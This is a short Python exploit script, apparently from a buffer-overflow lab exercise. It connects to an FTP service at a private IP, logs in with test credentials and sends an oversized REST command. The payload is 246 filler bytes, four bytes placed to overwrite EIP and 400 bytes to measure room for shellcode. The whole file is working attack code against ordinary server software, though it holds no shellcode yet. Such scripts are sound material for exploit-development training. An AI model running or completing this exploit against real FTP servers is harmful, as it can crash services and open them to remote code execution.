#!/usr/bin/python3
import socket

buffer = "\x41" * 246    # 246 As to trigger overflow
buffer += "\x42" * 4     # 4 Bs will overwrite EIP
buffer += "\x43" * 400   # Some Cs to show how much space we have available

print("Completed!!!")
s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
s.connect(('192.168.109.132', 1050))
s.recv(1024)
s.send(b'USER test\r\n')
s.recv(1024)
s.send(b'PASS test\r\n')
s.recv(1024)
s.send(b'REST ' + buffer.encode() + b'\r\n')
s.send(b'QUIT\r\n')
s.close()
